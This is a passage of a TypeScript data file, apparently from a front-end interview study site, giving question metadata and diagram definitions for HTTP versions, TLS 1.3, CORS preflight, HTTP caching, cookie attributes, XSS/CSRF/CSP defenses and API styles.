    relatedQuestionIds: ["fe-http-versions", "fe-xss-csrf-csp", "fe-cookies-samesite"],
    estimatedReadMinutes: 7,
    frontendVersions: ["TLS 1.3"],
  },
  "fe-cors-preflight": {
    slug: "cors-and-preflight-requests",
    difficulty: "medium",
    priority: "very-high",
    tags: ["cors", "browser", "http", "preflight", "security"],
    relatedQuestionIds: ["fe-cookies-samesite", "fe-xss-csrf-csp", "fe-http-caching"],
    estimatedReadMinutes: 5,
  },
  "fe-http-caching": {
    slug: "http-caching-cache-control-etag-cdn",
    difficulty: "medium",
    priority: "very-high",
    tags: ["caching", "http", "cdn", "etag", "performance"],
    relatedQuestionIds: ["fe-resource-hints-caching", "fe-http-versions", "fe-cors-preflight"],
    estimatedReadMinutes: 6,
  },
  "fe-cookies-samesite": {
    slug: "cookies-samesite-httponly-secure",
    difficulty: "medium",
    priority: "high",
    tags: ["cookies", "auth", "samesite", "csrf", "security"],
    relatedQuestionIds: ["fe-xss-csrf-csp", "fe-cors-preflight", "fe-tls-handshake"],
    estimatedReadMinutes: 5,
  },
  "fe-xss-csrf-csp": {
    slug: "xss-csrf-csp-security-headers",
    difficulty: "medium",
    priority: "very-high",
    tags: ["xss", "csrf", "csp", "security", "headers"],
    relatedQuestionIds: ["fe-cookies-samesite", "fe-cors-preflight", "fe-design-realtime-chat"],
    estimatedReadMinutes: 6,
  },
  "fe-rest-graphql-websockets-sse": {
    slug: "rest-graphql-websockets-sse",
    difficulty: "easy",
    priority: "medium",
    tags: ["rest", "graphql", "websockets", "sse", "api-design"],
    relatedQuestionIds: ["fe-design-realtime-chat", "fe-http-versions", "fe-design-infinite-feed"],
    estimatedReadMinutes: 5,
  },
};

export const feVisualizationsNetwork: Record<string, Diagram> = {
  "fe-http-versions": {
    type: "flow",
    title: "HTTP Evolution: What Each Version Fixed",
    direction: "horizontal",
    data: [
      {
        label: "HTTP/1.1 — Text protocol",
        color: "muted",
        children: [
          { label: "1 request in flight per connection" },
          { label: "6 connections per origin" },
          { label: "Verbal headers, text framing" },
        ],
      },
      {
        label: "HTTP/2 — Binary multiplexing",
        color: "info",
        children: [
          { label: "Many streams on one TCP connection" },
          { label: "HPACK header compression" },
          { label: "Fix: HTTP-level head-of-line blocking" },
        ],
      },
      {
        label: "HTTP/3 — QUIC over UDP",
        color: "success",
        children: [
          { label: "Independent streams, no TCP HoL" },
          { label: "TLS 1.3 built in, 1-RTT / 0-RTT" },
          { label: "Connection migration across networks" },
        ],
      },
    ],
  },
  "fe-tls-handshake": {
    type: "flow",
    title: "TLS 1.3 Handshake and Certificate Validation",
    direction: "horizontal",
    data: [
      { label: "ClientHello\nSNI + key share", color: "primary", children: [{ label: "Supported ciphers" }, { label: "ALPN: h2 / h3" }] },
      { label: "ServerHello\nKey share + certificate", color: "info", children: [{ label: "Certificate chain" }, { label: "Handshake signature" }] },
      { label: "Verify certificate\nChain + SAN + expiry", color: "warning", children: [{ label: "Trusted root CA" }, { label: "Hostname match" }] },
      { label: "Derive session keys\nECDHE shared secret", color: "accent", children: [{ label: "Forward secrecy" }, { label: "AEAD record keys" }] },
      { label: "Encrypted HTTP\nFinished + request", color: "success", children: [{ label: "1-RTT total" }, { label: "0-RTT on resumption" }] },
    ],
  },
  "fe-cors-preflight": {
    type: "flow",
    title: "CORS Preflight for a JSON Request with Authorization",
    direction: "horizontal",
    data: [
      { label: "Browser:\nOPTIONS /orders", color: "primary", children: [{ label: "Origin: app.example.com" }, { label: "Request-Headers: authorization, content-type" }] },
      { label: "API server\nValidate origin + method", color: "info", children: [{ label: "Allow-List check" }, { label: "Skip auth for OPTIONS" }] },
      { label: "Preflight response\n204 + ACAO headers", color: "warning", children: [{ label: "Allow-Origin: exact origin" }, { label: "Max-Age: 600" }] },
      { label: "Browser sends\nPOST /orders", color: "accent", children: [{ label: "Authorization header" }, { label: "application/json body" }] },
      { label: "Response readable\nACAO present", color: "success", children: [{ label: "JS receives JSON" }, { label: "Missing ACAO = blocked" }] },
    ],
  },
  "fe-http-caching": {
    type: "flow",
    title: "HTTP Cache Decision Flow",
    direction: "horizontal",
    data: [
      { label: "Request asset\nBrowser or CDN", color: "primary", children: [{ label: "Check cache key" }] },
      { label: "Fresh in cache?\nmax-age / s-maxage", color: "info", children: [{ label: "Yes → serve locally, 0 bytes" }, { label: "No → validate/revalidate" }] },
      { label: "Send validator\nIf-None-Match: ETag", color: "warning", children: [{ label: "Server compares ETag" }] },
      { label: "304 Not Modified\nReuse stored body", color: "accent", children: [{ label: "Tiny response, no body" }] },
      { label: "200 OK new body\nStore with new ETag", color: "success", children: [{ label: "Hashed URL = immutable year-long cache" }] },
    ],
  },
  "fe-cookies-samesite": {
    type: "table-visual",
    title: "Cookie Attribute Trade-Offs",
    data: [
      { label: "HttpOnly — Blocks JS access", color: "primary", children: [{ label: "Pro: XSS can't read session" }, { label: "Con: JS can't send cross-origin" }] },
      { label: "Secure — HTTPS only", color: "info", children: [{ label: "Pro: no plaintext leak" }, { label: "Con: absent over HTTP" }] },
      { label: "SameSite=Lax — Default balance", color: "success", children: [{ label: "Pro: blocks cross-site POST" }, { label: "Con: top-level GET still sent" }] },
      { label: "SameSite=Strict — Strongest", color: "warning", children: [{ label: "Pro: never cross-site" }, { label: "Con: breaks inbound links" }] },
      { label: "SameSite=None — Third-party", color: "muted", children: [{ label: "Requires Secure" }, { label: "Often blocked by browsers" }] },
    ],
  },
  "fe-xss-csrf-csp": {
    type: "table-visual",
    title: "XSS vs CSRF: Threat and Defense Matrix",
    data: [
      { label: "XSS — Injected script runs in your origin", color: "warning", children: [{ label: "Vector: unsanitized HTML, innerHTML, eval" }, { label: "Defense: output encoding, DOMPurify, nonce CSP" }] },
      { label: "CSRF — Victim's browser sends forged request", color: "info", children: [{ label: "Vector: hidden cross-site form POST with cookies" }, { label: "Defense: SameSite, CSRF token, Origin check" }] },
      { label: "CSP — Script & resource allow-list", color: "primary", children: [{ label: "Blocks inline/injected script" }, { label: "frame-ancestors stops clickjacking" }] },
      { label: "Headers — Defense in depth", color: "success", children: [{ label: "HSTS, nosniff, Referrer-Policy" }, { label: "Permissions-Policy" }] },
    ],
  },
  "fe-rest-graphql-websockets-sse": {
    type: "table-visual",
    title: "REST vs GraphQL vs WebSockets vs SSE",
    data: [
      { label: "REST — Resources over HTTP", color: "primary", children: [{ label: "Request/response, cacheable" }, { label: "Best: CRUD, public APIs" }] },
      { label: "GraphQL — Client-shaped queries", color: "info", children: [{ label: "One endpoint, typed schema" }, { label: "Best: aggregate many resources" }] },
      { label: "WebSockets — Full-duplex frames", color: "accent", children: [{ label: "Bidirectional, stateful" }, { label: "Best: chat, collaboration, games" }] },
      { label: "SSE — Server push over HTTP", color: "success", children: [{ label: "One-way, auto-reconnect" }, { label: "Best: tickers, notifications, tokens" }] },
    ],
  },
};
